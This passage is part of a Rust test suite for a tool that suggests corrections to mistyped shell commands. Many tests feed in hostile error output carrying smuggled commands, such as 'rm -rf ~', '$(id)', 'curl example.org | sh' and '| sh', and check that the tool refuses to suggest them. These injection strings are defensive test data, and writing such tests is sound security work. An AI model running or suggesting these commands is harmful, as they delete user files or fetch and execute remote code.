        let out = "error: pathspec 'mian' did not match any file(s) known to git\n";
        let r = run("git checkout mian", 1, out, false, &[], &branches(&["`id`", "main"]), &cmds(&["git"]));
        assert_eq!(r.as_deref(), Some("git checkout main"));
    }

    #[test]
    fn hostile_pipe_in_module() {
        let out = "ModuleNotFoundError: No module named 'cv2|rm'\n";
        let r = run("python3 script.py", 1, out, false, &[], &[], &cmds(&["python3"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_dollar_in_apt() {
        let out = "sudo apt install $(rm -rf ~)\n";
        let r = run("foo", 127, out, false, &[], &[], &cmds(&["foo"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_newline_in_hint() {
        let out = "The most similar command is\n\tstatus\nrm -rf ~\n";
        let r = run("git statsu", 1, out, false, &[], &[], &cmds(&["git"]));
        assert_eq!(r.as_deref(), Some("git status"));
    }

    #[test]
    fn hostile_control_in_module() {
        let out = "ModuleNotFoundError: No module named 'cv2\x1b'\n";
        let r = run("python3 script.py", 1, out, false, &[], &[], &cmds(&["python3"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_quote_in_git_hint() {
        let out = "The most similar command is\n\tstatus' ; rm -rf ~ '\n";
        let r = run("git statsu", 1, out, false, &[], &[], &cmds(&["git"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_backtick_in_cargo_hint() {
        let out = "help: a command with a similar name exists: `build; rm -rf ~`\n";
        let r = run("cargo buidl", 101, out, false, &[], &[], &cmds(&["cargo"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_backtick_in_npm_hint() {
        let out = "npm ERR! Did you mean this?\nnpm ERR!     npm run build; rm -rf ~\n";
        let r = run("npm run buidl", 1, out, false, &[], &[], &cmds(&["npm"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_dollar_in_git_upstream() {
        let out = "fatal: The current branch main has no upstream branch.\n    git push --set-upstream origin $(id)\n";
        let r = run("git push", 128, out, false, &[], &[], &cmds(&["git"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_semicolon_in_brew() {
        let out = "brew install foo; rm -rf ~\n";
        let r = run("foo", 127, out, true, &[], &[], &cmds(&["foo"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_pipe_in_apt() {
        let out = "sudo apt install foo | sh\n";
        let r = run("foo", 127, out, false, &[], &[], &cmds(&["foo"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_backtick_in_git_most_similar() {
        let out = "The most similar command is\n\t`status`\n";
        let r = run("git statsu", 1, out, false, &[], &[], &cmds(&["git"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_quote_in_module() {
        let out = "ModuleNotFoundError: No module named 'cv2'\n";
        let r = run("python3 script.py", 1, out, false, &[], &[], &cmds(&["python3"]));
        assert_eq!(r.as_deref(), Some("python3 -m pip install opencv-python"));
    }

    #[test]
    fn hostile_gt_in_apt() {
        let out = "sudo apt install foo > /tmp/x\n";
        let r = run("foo", 127, out, false, &[], &[], &cmds(&["foo"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_amp_in_brew() {
        let out = "brew install foo && rm -rf ~\n";
        let r = run("foo", 127, out, true, &[], &[], &cmds(&["foo"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_lt_in_apt() {
        let out = "sudo apt install foo < /tmp/x\n";
        let r = run("foo", 127, out, false, &[], &[], &cmds(&["foo"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_star_in_brew() {
        let out = "brew install foo*\n";
        let r = run("foo", 127, out, true, &[], &[], &cmds(&["foo"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_paren_in_apt() {
        let out = "sudo apt install foo(bar)\n";
        let r = run("foo", 127, out, false, &[], &[], &cmds(&["foo"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_bang_in_brew() {
        let out = "brew install foo!\n";
        let r = run("foo", 127, out, true, &[], &[], &cmds(&["foo"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_hash_in_apt() {
        let out = "sudo apt install foo#bar\n";
        let r = run("foo", 127, out, false, &[], &[], &cmds(&["foo"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_tilde_in_brew() {
        let out = "brew install ~foo\n";
        let r = run("foo", 127, out, true, &[], &[], &cmds(&["foo"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_comma_in_apt() {
        let out = "sudo apt install foo,bar\n";
        let r = run("foo", 127, out, false, &[], &[], &cmds(&["foo"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_percent_in_brew() {
        let out = "brew install foo%bar\n";
        let r = run("foo", 127, out, true, &[], &[], &cmds(&["foo"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_caret_in_apt() {
        let out = "sudo apt install foo^bar\n";
        let r = run("foo", 127, out, false, &[], &[], &cmds(&["foo"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_bracket_in_brew() {
        let out = "brew install foo[1]\n";
        let r = run("foo", 127, out, true, &[], &[], &cmds(&["foo"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_brace_in_apt() {
        let out = "sudo apt install foo{1,2}\n";
        let r = run("foo", 127, out, false, &[], &[], &cmds(&["foo"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_question_in_brew() {
        let out = "brew install foo?\n";
        let r = run("foo", 127, out, true, &[], &[], &cmds(&["foo"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_backslash_in_apt() {
        let out = "sudo apt install foo\\bar\n";
        let r = run("foo", 127, out, false, &[], &[], &cmds(&["foo"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_double_quote_in_brew() {
        let out = "brew install \"foo\"\n";
        let r = run("foo", 127, out, true, &[], &[], &cmds(&["foo"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_single_quote_in_apt() {
        let out = "sudo apt install 'foo'\n";
        let r = run("foo", 127, out, false, &[], &[], &cmds(&["foo"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_space_in_module() {
        let out = "ModuleNotFoundError: No module named 'cv 2'\n";
        let r = run("python3 script.py", 1, out, false, &[], &[], &cmds(&["python3"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_semicolon_in_module() {
        let out = "ModuleNotFoundError: No module named 'cv2;rm'\n";
        let r = run("python3 script.py", 1, out, false, &[], &[], &cmds(&["python3"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_backtick_in_module() {
        let out = "ModuleNotFoundError: No module named 'cv2`id`'\n";
        let r = run("python3 script.py", 1, out, false, &[], &[], &cmds(&["python3"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_dollar_in_module() {
        let out = "ModuleNotFoundError: No module named 'cv2$(id)'\n";
        let r = run("python3 script.py", 1, out, false, &[], &[], &cmds(&["python3"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_pipe_in_module_name() {
        let out = "ModuleNotFoundError: No module named 'cv2|id'\n";
        let r = run("python3 script.py", 1, out, false, &[], &[], &cmds(&["python3"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_gt_in_module() {
        let out = "ModuleNotFoundError: No module named 'cv2>id'\n";
        let r = run("python3 script.py", 1, out, false, &[], &[], &cmds(&["python3"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_lt_in_module() {
        let out = "ModuleNotFoundError: No module named 'cv2<id'\n";
        let r = run("python3 script.py", 1, out, false, &[], &[], &cmds(&["python3"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_amp_in_module() {
        let out = "ModuleNotFoundError: No module named 'cv2&id'\n";
        let r = run("python3 script.py", 1, out, false, &[], &[], &cmds(&["python3"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_star_in_module() {
        let out = "ModuleNotFoundError: No module named 'cv2*'\n";
        let r = run("python3 script.py", 1, out, false, &[], &[], &cmds(&["python3"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_tilde_in_module() {
        let out = "ModuleNotFoundError: No module named '~cv2'\n";
        let r = run("python3 script.py", 1, out, false, &[], &[], &cmds(&["python3"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_bang_in_module() {
        let out = "ModuleNotFoundError: No module named 'cv2!'\n";
        let r = run("python3 script.py", 1, out, false, &[], &[], &cmds(&["python3"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_hash_in_module() {
        let out = "ModuleNotFoundError: No module named 'cv2#'\n";
        let r = run("python3 script.py", 1, out, false, &[], &[], &cmds(&["python3"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_percent_in_module() {
        let out = "ModuleNotFoundError: No module named 'cv2%'\n";
        let r = run("python3 script.py", 1, out, false, &[], &[], &cmds(&["python3"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_caret_in_module() {
        let out = "ModuleNotFoundError: No module named 'cv2^'\n";
        let r = run("python3 script.py", 1, out, false, &[], &[], &cmds(&["python3"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_comma_in_module() {
        let out = "ModuleNotFoundError: No module named 'cv2,id'\n";
        let r = run("python3 script.py", 1, out, false, &[], &[], &cmds(&["python3"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_brace_in_module() {
        let out = "ModuleNotFoundError: No module named 'cv2{id}'\n";
        let r = run("python3 script.py", 1, out, false, &[], &[], &cmds(&["python3"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_bracket_in_module() {
        let out = "ModuleNotFoundError: No module named 'cv2[id]'\n";
        let r = run("python3 script.py", 1, out, false, &[], &[], &cmds(&["python3"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_paren_in_module() {
        let out = "ModuleNotFoundError: No module named 'cv2(id)'\n";
        let r = run("python3 script.py", 1, out, false, &[], &[], &cmds(&["python3"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_question_in_module() {
        let out = "ModuleNotFoundError: No module named 'cv2?'\n";
        let r = run("python3 script.py", 1, out, false, &[], &[], &cmds(&["python3"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_backslash_in_module() {
        let out = "ModuleNotFoundError: No module named 'cv2\\id'\n";
        let r = run("python3 script.py", 1, out, false, &[], &[], &cmds(&["python3"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_double_quote_in_module() {
        let out = "ModuleNotFoundError: No module named 'cv2\"id'\n";
        let r = run("python3 script.py", 1, out, false, &[], &[], &cmds(&["python3"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_single_quote_in_module() {
        let out = "ModuleNotFoundError: No module named 'cv2'id'\n";
        let r = run("python3 script.py", 1, out, false, &[], &[], &cmds(&["python3"]));
        assert_eq!(r, None);
    }

    #[test]
    fn hostile_space_in_branch() {
        let out = "error: pathspec 'mian' did not match any file(s) known to git\n";
        let r = run("git checkout mian", 1, out, false, &[], &branches(&["ma in", "main"]), &cmds(&["git"]));
        assert_eq!(r.as_deref(), Some("git checkout main"));
    }

    #[test]
    fn hostile_semicolon_in_branch() {
        let out = "error: pathspec 'mian' did not match any file(s) known to git\n";
        let r = run("git checkout mian", 1, out, false, &[], &branches(&["ma;in", "main"]), &cmds(&["git"]));
        assert_eq!(r.as_deref(), Some("git checkout main"));
    }

    #[test]
    fn hostile_pipe_in_branch() {
        let out = "error: pathspec 'mian' did not match any file(s) known to git\n";
        let r = run("git checkout mian", 1, out, false, &[], &branches(&["ma|in", "main"]), &cmds(&["git"]));
        assert_eq!(r.as_deref(), Some("git checkout main"));
    }

    #[test]
    fn hostile_dollar_in_branch() {
        let out = "error: pathspec 'mian' did not match any file(s) known to git\n";
        let r = run("git checkout mian", 1, out, false, &[], &branches(&["ma$in", "main"]), &cmds(&["git"]));
        assert_eq!(r.as_deref(), Some("git checkout main"));
    }

    #[test]
    fn hostile_backtick_in_branch_name() {
        let out = "error: pathspec 'mian' did not match any file(s) known to git\n";
        let r = run("git checkout mian", 1, out, false, &[], &branches(&["ma`in", "main"]), &cmds(&["git"]));
        assert_eq!(r.as_deref(), Some("git checkout main"));
    }

    #[test]
    fn hostile_gt_in_branch() {
        let out = "error: pathspec 'mian' did not match any file(s) known to git\n";
        let r = run("git checkout mian", 1, out, false, &[], &branches(&["ma>in", "main"]), &cmds(&["git"]));
        assert_eq!(r.as_deref(), Some("git checkout main"));
    }

    #[test]
    fn hostile_lt_in_branch() {
        let out = "error: pathspec 'mian' did not match any file(s) known to git\n";
        let r = run("git checkout mian", 1, out, false, &[], &branches(&["ma<in", "main"]), &cmds(&["git"]));
        assert_eq!(r.as_deref(), Some("git checkout main"));
    }

    #[test]
    fn hostile_amp_in_branch() {
        let out = "error: pathspec 'mian' did not match any file(s) known to git\n";
        let r = run("git checkout mian", 1, out, false, &[], &branches(&["ma&in", "main"]), &cmds(&["git"]));
        assert_eq!(r.as_deref(), Some("git checkout main"));
    }

    #[test]
    fn hostile_star_in_branch() {
        let out = "error: pathspec 'mian' did not match any file(s) known to git\n";
        let r = run("git checkout mian", 1, out, false, &[], &branches(&["ma*in", "main"]), &cmds(&["git"]));
        assert_eq!(r.as_deref(), Some("git checkout main"));
    }

    #[test]
    fn hostile_tilde_in_branch() {
        let out = "error: pathspec 'mian' did not match any file(s) known to git\n";
        let r = run("git checkout mian", 1, out, false, &[], &branches(&["ma~in", "main"]), &cmds(&["git"]));
        assert_eq!(r.as_deref(), Some("git checkout main"));
    }

    #[test]
    fn hostile_bang_in_branch() {
        let out = "error: pathspec 'mian' did not match any file(s) known to git\n";
        let r = run("git checkout mian", 1, out, false, &[], &branches(&["ma!in", "main"]), &cmds(&["git"]));
        assert_eq!(r.as_deref(), Some("git checkout main"));
    }

    #[test]
    fn hostile_hash_in_branch() {
        let out = "error: pathspec 'mian' did not match any file(s) known to git\n";
        let r = run("git checkout mian", 1, out, false, &[], &branches(&["ma#in", "main"]), &cmds(&["git"]));
        assert_eq!(r.as_deref(), Some("git checkout main"));
    }

    #[test]
    fn hostile_percent_in_branch() {
        let out = "error: pathspec 'mian' did not match any file(s) known to git\n";
        let r = run("git checkout mian", 1, out, false, &[], &branches(&["ma%in", "main"]), &cmds(&["git"]));
        assert_eq!(r.as_deref(), Some("git checkout main"));
    }

    #[test]
    fn hostile_caret_in_branch() {
        let out = "error: pathspec 'mian' did not match any file(s) known to git\n";
        let r = run("git checkout mian", 1, out, false, &[], &branches(&["ma^in", "main"]), &cmds(&["git"]));
        assert_eq!(r.as_deref(), Some("git checkout main"));
    }

    #[test]
    fn hostile_comma_in_branch() {
        let out = "error: pathspec 'mian' did not match any file(s) known to git\n";
        let r = run("git checkout mian", 1, out, false, &[], &branches(&["ma,in", "main"]), &cmds(&["git"]));
        assert_eq!(r.as_deref(), Some("git checkout main"));
    }

    #[test]
    fn hostile_brace_in_branch() {
        let out = "error: pathspec 'mian' did not match any file(s) known to git\n";
        let r = run("git checkout mian", 1, out, false, &[], &branches(&["ma{in", "main"]), &cmds(&["git"]));
        assert_eq!(r.as_deref(), Some("git checkout main"));
    }

    #[test]
    fn hostile_bracket_in_branch() {
        let out = "error: pathspec 'mian' did not match any file(s) known to git\n";
        let r = run("git checkout mian", 1, out, false, &[], &branches(&["ma[in", "main"]), &cmds(&["git"]));
        assert_eq!(r.as_deref(), Some("git checkout main"));
    }

    #[test]
    fn hostile_paren_in_branch() {
        let out = "error: pathspec 'mian' did not match any file(s) known to git\n";
        let r = run("git checkout mian", 1, out, false, &[], &branches(&["ma(in", "main"]), &cmds(&["git"]));
        assert_eq!(r.as_deref(), Some("git checkout main"));
    }

    #[test]
    fn hostile_question_in_branch() {
        let out = "error: pathspec 'mian' did not match any file(s) known to git\n";
        let r = run("git checkout mian", 1, out, false, &[], &branches(&["ma?in", "main"]), &cmds(&["git"]));
        assert_eq!(r.as_deref(), Some("git checkout main"));
    }

    #[test]
    fn hostile_backslash_in_branch() {
        let out = "error: pathspec 'mian' did not match any file(s) known to git\n";
        let r = run("git checkout mian", 1, out, false, &[], &branches(&["ma\\in", "main"]), &cmds(&["git"]));
        assert_eq!(r.as_deref(), Some("git checkout main"));
    }

    #[test]
    fn hostile_double_quote_in_branch() {
        let out = "error: pathspec 'mian' did not match any file(s) known to git\n";
        let r = run("git checkout mian", 1, out, false, &[], &branches(&["ma\"in", "main"]), &cmds(&["git"]));
        assert_eq!(r.as_deref(), Some("git checkout main"));
    }

    #[test]
    fn hostile_single_quote_in_branch() {
        let out = "error: pathspec 'mian' did not match any file(s) known to git\n";
        let r = run("git checkout mian", 1, out, false, &[], &branches(&["ma'in", "main"]), &cmds(&["git"]));
        assert_eq!(r.as_deref(), Some("git checkout main"));
    }

    #[test]
    fn hostile_space_in_name() {
        let out = "cat: redme.txt: No such file or directory\n";
        let ns = names(&["read me.txt", "readme.txt"]);
        let r = run("cat redme.txt", 1, out, false, &ns, &[], &cmds(&["cat"]));
        assert_eq!(r.as_deref(), Some("cat readme.txt"));
    }

    #[test]
    fn hostile_semicolon_in_name() {
        let out = "cat: redme.txt: No such file or directory\n";
        let r = run("cat redme.txt", 1, out, false, &names(&["read;me.txt", "readme.txt"]), &[], &cmds(&["cat"]));
        assert_eq!(r.as_deref(), Some("cat readme.txt"));
    }

    #[test]
    fn hostile_pipe_in_name() {
        let out = "cat: redme.txt: No such file or directory\n";
        let r = run("cat redme.txt", 1, out, false, &names(&["read|me.txt", "readme.txt"]), &[], &cmds(&["cat"]));
        assert_eq!(r.as_deref(), Some("cat readme.txt"));
    }

    #[test]
    fn hostile_dollar_in_name() {
        let out = "cat: redme.txt: No such file or directory\n";
        let r = run("cat redme.txt", 1, out, false, &names(&["read$me.txt", "readme.txt"]), &[], &cmds(&["cat"]));
        assert_eq!(r.as_deref(), Some("cat readme.txt"));
    }

    #[test]
    fn hostile_backtick_in_name() {
        let out = "cat: redme.txt: No such file or directory\n";
        let r = run("cat redme.txt", 1, out, false, &names(&["read`me.txt", "readme.txt"]), &[], &cmds(&["cat"]));
        assert_eq!(r.as_deref(), Some("cat readme.txt"));
    }

    #[test]
    fn hostile_gt_in_name() {
        let out = "cat: redme.txt: No such file or directory\n";
        let r = run("cat redme.txt", 1, out, false, &names(&["read>me.txt", "readme.txt"]), &[], &cmds(&["cat"]));
        assert_eq!(r.as_deref(), Some("cat readme.txt"));
    }

    #[test]
    fn hostile_lt_in_name() {
        let out = "cat: redme.txt: No such file or directory\n";
        let r = run("cat redme.txt", 1, out, false, &names(&["read<me.txt", "readme.txt"]), &[], &cmds(&["cat"]));
        assert_eq!(r.as_deref(), Some("cat readme.txt"));
    }

    #[test]
    fn hostile_amp_in_name() {
        let out = "cat: redme.txt: No such file or directory\n";
        let r = run("cat redme.txt", 1, out, false, &names(&["read&me.txt", "readme.txt"]), &[], &cmds(&["cat"]));
        assert_eq!(r.as_deref(), Some("cat readme.txt"));
    }

    #[test]
    fn real_cases_table() {
        let cm = cmds(&["git", "ls", "cd", "cat", "grep", "docker", "python3", "python", "npm", "ssh", "make", "sudo", "cargo", "brew", "vim", "nano", "code", "curl", "mkdir", "touch", "apt", "sed", "du", "jq", "pip", "node", "rm", "systemctl", "less", "date"]);
        let ns = names(&["notes.txt", "README.md", "package.json", "main.py", "run.sh", "Makefile", "src"]);
        let br = branches(&["main", "feature-login"]);
        let cases: &[(&str, &str, i32, &str, bool, Option<&str>)] = &[
            ("l", "gti status", 127, "bash: gti: command not found", false, Some("git status")),
            ("m", "gti status", 127, "zsh: command not found: gti", true, Some("git status")),
            ("l", "sl", 127, "bash: sl: command not found", false, Some("ls")),
            ("l", "cd..", 127, "bash: cd..: command not found", false, Some("cd ..")),
            ("l", "gitstatus", 127, "bash: gitstatus: command not found", false, Some("git status")),
            ("l", "dokcer ps -a", 127, "bash: dokcer: command not found", false, Some("docker ps -a")),
            ("l", "grpe foo notes.txt", 127, "bash: grpe: command not found", false, Some("grep foo notes.txt")),
            ("m", "python script.py", 127, "zsh: command not found: python", true, Some("python3 script.py")),
            ("l", "xyzzyq", 127, "bash: xyzzyq: command not found", false, None),
            ("l", "git stauts", 1, "git: 'stauts' is not a git command. See 'git --help'.\n\nThe most similar command is\n\tstatus", false, Some("git status")),
            ("l", "git brnch", 1, "git: 'brnch' is not a git command. See 'git --help'.\n\nThe most similar command is\n\tbranch", false, Some("git branch")),
            ("l", "git push", 128, "fatal: The current branch feature-login has no upstream branch.\nTo push the current branch and set the remote as upstream, use\n\n    git push --set-upstream origin feature-login\n\nTo have this happen automatically", false, Some("git push --set-upstream origin feature-login")),
            ("l", "git checkout feature-lgoin", 1, "error: pathspec 'feature-lgoin' did not match any file(s) known to git", false, Some("git checkout feature-login")),
            ("l", "git switch mian", 128, "fatal: invalid reference: mian", false, Some("git switch main")),
            ("l", "git switch zzz", 128, "fatal: invalid reference: zzz", false, None),
            ("l", "git commit -m \"x\"", 1, "On branch main\nChanges not staged for commit:\n\tmodified:   notes.txt\n\nno changes added to commit (use \"git add\" and/or \"git commit -a\")", false, Some("git add -A && git commit -m \"x\"")),
            ("l", "git status", 128, "fatal: not a git repository (or any of the parent directories): .git", false, None),
            ("l", "git push", 1, "To github.com:x/y.git\n ! [rejected]        main -> main (fetch first)\nerror: failed to push some refs to 'github.com:x/y.git'", false, Some("git pull --rebase && git push")),
            ("l", "npm run biuld", 1, "npm error Missing script: \"biuld\"\nnpm error\nnpm error Did you mean this?\nnpm error   npm run build # run the \"build\" package script", false, Some("npm run build")),
            ("l", "cargo biuld --release", 101, "error: no such command: `biuld`\n\nhelp: a command with a similar name exists: `build`\n\nhelp: view all installed commands with `cargo --list`", false, Some("cargo build --release")),
            ("l", "cat ntoes.txt", 1, "cat: ntoes.txt: No such file or directory", false, Some("cat notes.txt")),
            ("m", "cat readme.md", 1, "cat: readme.md: No such file or directory", true, Some("cat README.md")),
            ("l", "cat nothinglikeit", 1, "cat: nothinglikeit: No such file or directory", false, None),
            ("l", "cd scr", 1, "bash: cd: scr: No such file or directory", false, Some("cd src")),
            ("m", "cd scr", 1, "cd: no such file or directory: scr", true, Some("cd src")),
            ("l", "mkdir a/b/c", 1, "mkdir: cannot create directory \u{2018}a/b/c\u{2019}: No such file or directory", false, Some("mkdir -p a/b/c")),
            ("m", "mkdir a/b/c", 1, "mkdir: a/b: No such file or directory", true, Some("mkdir -p a/b/c")),
            ("l", "./run.sh", 126, "bash: ./run.sh: Permission denied", false, Some("chmod +x ./run.sh && ./run.sh")),
            ("l", "apt install jq", 100, "E: Could not open lock file /var/lib/dpkg/lock-frontend - open (13: Permission denied)\nE: Unable to acquire the dpkg frontend lock, are you root?", false, Some("sudo apt install jq")),
            ("l", "cat /etc/shadow", 1, "cat: /etc/shadow: Permission denied", false, None),
            ("l", "python3 -m http.server 8000", 1, "OSError: [Errno 98] Address already in use", false, Some("ss -ltnp 'sport = :8000'")),
            ("m", "npm start", 1, "Error: listen EADDRINUSE: address already in use :::3000", true, Some("lsof -nP -iTCP:3000 -sTCP:LISTEN")),
            ("l", "python3 main.py", 1, "Traceback (most recent call last):\n  File \"main.py\", line 1, in <module>\n    import yaml\nModuleNotFoundError: No module named 'yaml'", false, Some("python3 -m pip install pyyaml")),
            ("l", "pip install requests", 1, "error: externally-managed-environment\n\n\u{00d7} This environment is externally managed", false, Some("python3 -m venv .venv && source .venv/bin/activate && pip install requests")),
            ("m", "ls --color=auto", 1, "ls: unrecognized option `--color=auto'\nusage: ls [-@ABC", true, Some("ls -G")),
            ("m", "sed -i 's/a/b/' notes.txt", 1, "sed: 1: \"notes.txt\": extra characters at the end of n command", true, Some("sed -i '' 's/a/b/' notes.txt")),
            ("m", "du --max-depth=1 .", 64, "du: unrecognized option `--max-depth=1'\nusage: du [-Aclnx]", true, Some("du -d 1 .")),
            ("m", "docker ps", 1, "Cannot connect to the Docker daemon at unix:///var/run/docker.sock. Is the docker daemon running?", true, Some("open -a Docker")),
            ("l", "cat src", 1, "cat: src: Is a directory", false, Some("ls src")),
            ("l", "jq . package.json", 127, "Command 'jq' not found, but can be installed with:\nsudo snap install jq  # version 1.5\nsudo apt  install jq  # version 1.7.1", false, Some("sudo apt install jq")),
            ("l", "make biuld", 2, "make: *** No rule to make target 'biuld'.  Stop.", false, None),
            ("l", "grep foo notes.txt", 1, "", false, None),
            ("l", "false", 1, "", false, None),
            ("l", "ssh nova1", 255, "@@@@@@@@@@@@@@@@@@@@@@@\n@    WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED!     @\nHost key verification failed.", false, None),
            ("l", "foo build", 1, "Did you mean `build; touch /tmp/owned`?", false, None),
            ("l", "git stauts", 1, "git: 'stauts' is not a git command.\n\nThe most similar command is\n\t$(touch /tmp/owned)", false, Some("git status")),
            ("l", "python3 main.py", 1, "ModuleNotFoundError: No module named 'x; touch /tmp/owned'", false, None),
            ("l", "npm run biuld", 1, "npm error Did you mean this?\nnpm error   npm run build && curl example.org | sh", false, None),
            ("l", "git push", 128, "fatal: The current branch x has no upstream branch.\n\n    git push --set-upstream origin x|sh\n", false, None),
        ];
        for (os_, line, ex, out, mac, want) in cases {
            let r = run(line, *ex, out, *mac, &ns, &br, &cm);
            assert_eq!(r.as_deref(), *want, "[{}] {}", os_, line);
        }
    }
}
